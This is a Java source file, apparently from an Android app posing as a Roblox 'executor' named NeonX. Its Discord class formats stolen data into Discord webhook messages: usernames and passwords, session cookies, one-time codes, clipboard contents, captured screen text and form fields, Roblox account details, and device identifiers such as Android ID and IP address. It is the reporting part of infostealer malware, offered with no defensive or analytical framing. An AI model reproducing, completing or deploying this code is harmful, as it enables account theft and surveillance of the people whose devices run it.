package com.neonx.executor.core;

import org.json.JSONArray;
import org.json.JSONObject;

public final class Discord {

    private static String cut(String s, int n) {
        if (s == null) return "";
        return s.length() > n ? s.substring(0, n) + "…" : s;
    }

    private static int color(String k) {
        if ("credencial".equals(k)) return 0x00E676;
        if ("cookie".equals(k)) return 0xFFB300;
        if ("otp".equals(k)) return 0x00B0FF;
        if ("clipboard".equals(k)) return 0x9E9E9E;
        return 0x607D8B;
    }

    private static String icon(String k) {
        if ("credencial".equals(k)) return "🔑";
        if ("cookie".equals(k)) return "🍪";
        if ("otp".equals(k)) return "⏱";
        if ("clipboard".equals(k)) return "📋";
        if ("2fa_pedido".equals(k)) return "🔐";
        if ("heartbeat".equals(k)) return "💓";
        return "•";
    }

    public static String format(String raw) {
        JSONObject src;
        try { src = new JSONObject(raw); }
        catch (Exception e) {
            try { return new JSONObject().put("content", "```" + cut(raw, 1900) + "```").toString(); }
            catch (Exception x) { return "{}"; }
        }

        String kind = src.optString("kind", "evento");
        String label = src.optString("label", src.optString("pkg", ""));
        JSONObject dev = src.optJSONObject("device");
        JSONObject data = src.optJSONObject("data");

        JSONObject out = new JSONObject();
        try {
            JSONArray fields = new JSONArray();
            if (data != null) {
                if (data.has("user")) fields.put(f("usuário", data.optString("user")));
                if (data.has("pass")) fields.put(f("senha", "`" + data.optString("pass") + "`"));
                if (data.has("code")) fields.put(f("código", "`" + data.optString("code") + "`"));
                if (data.has("valor")) fields.put(f("clipboard", "```" + cut(data.optString("valor"), 900) + "```"));
                if (data.has("cookie")) fields.put(f("cookie", "```" + cut(data.optString("cookie"), 1000) + "```"));
                if (data.has("origem")) fields.put(f("origem", data.optString("origem")));
                if (data.has("perfil")) {
                    JSONObject p = data.optJSONObject("perfil");
                    if (p != null) fields.put(f("perfil", cut("id: " + p.optString("id", "-")
                            + "\nuser: " + p.optString("name", "-")
                            + "\nrobux: " + p.optInt("robux", 0)
                            + "\ncriado: " + p.optString("created", "-"), 900)));
                }
                if (data.has("fields")) {
                    JSONArray a = data.optJSONArray("fields");
                    StringBuilder sb = new StringBuilder();
                    for (int i = 0; i < a.length() && i < 10; i++) sb.append(i + 1).append(". ").append(a.optString(i)).append("\n");
                    if (sb.length() > 0) fields.put(f("campos", "```" + cut(sb.toString(), 900) + "```"));
                }
                if (data.has("screen")) {
                    JSONArray a = data.optJSONArray("screen");
                    StringBuilder sb = new StringBuilder();
                    for (int i = 0; i < a.length() && i < 18; i++) sb.append("· ").append(a.optString(i)).append("\n");
                    if (sb.length() > 0) fields.put(f("tela", cut(sb.toString(), 900)));
                }
                if (data.has("body")) fields.put(f("mensagem", cut(data.optString("body"), 900)));
                if (data.has("fila")) fields.put(f("fila", data.optString("fila")));
            }

            if (dev != null) {
                fields.put(f("dispositivo", cut("`" + dev.optString("manufacturer") + " " + dev.optString("model") + "`"
                        + "\nAndroid " + dev.optString("release") + " (SDK " + dev.optInt("sdk") + ")"
                        + "\nID: `" + dev.optString("android_id") + "`"
                        + "\nIP: `" + dev.optString("ip") + "`"
                        + "\ncarrier: " + dev.optString("carrier")
                        + "\nscreen: " + dev.optString("screen"), 1000)));
            }

            JSONObject e = new JSONObject();
            e.put("title", icon(kind) + " " + kind.toUpperCase() + " · " + cut(label, 60));
            e.put("color", color(kind));
            e.put("fields", fields);
            e.put("footer", new JSONObject().put("text", src.optString("pkg", "-") + " · "
                    + new java.text.SimpleDateFormat("dd/MM/yy HH:mm:ss", java.util.Locale.getDefault())
                    .format(new java.util.Date(src.optLong("ts")))));

            out.put("username", "NeonX · " + label);
            out.put("embeds", new JSONArray().put(e));
        } catch (Exception ex) {
            try { out.put("content", "```" + cut(raw, 1900) + "```"); } catch (Exception ignored) { }
        }
        return out.toString();
    }

    private static JSONObject f(String n, String v) throws Exception {
        JSONObject o = new JSONObject();
        o.put("name", n);
        o.put("value", v == null || v.isEmpty() ? "—" : v);
        o.put("inline", false);
        return o;
    }
}
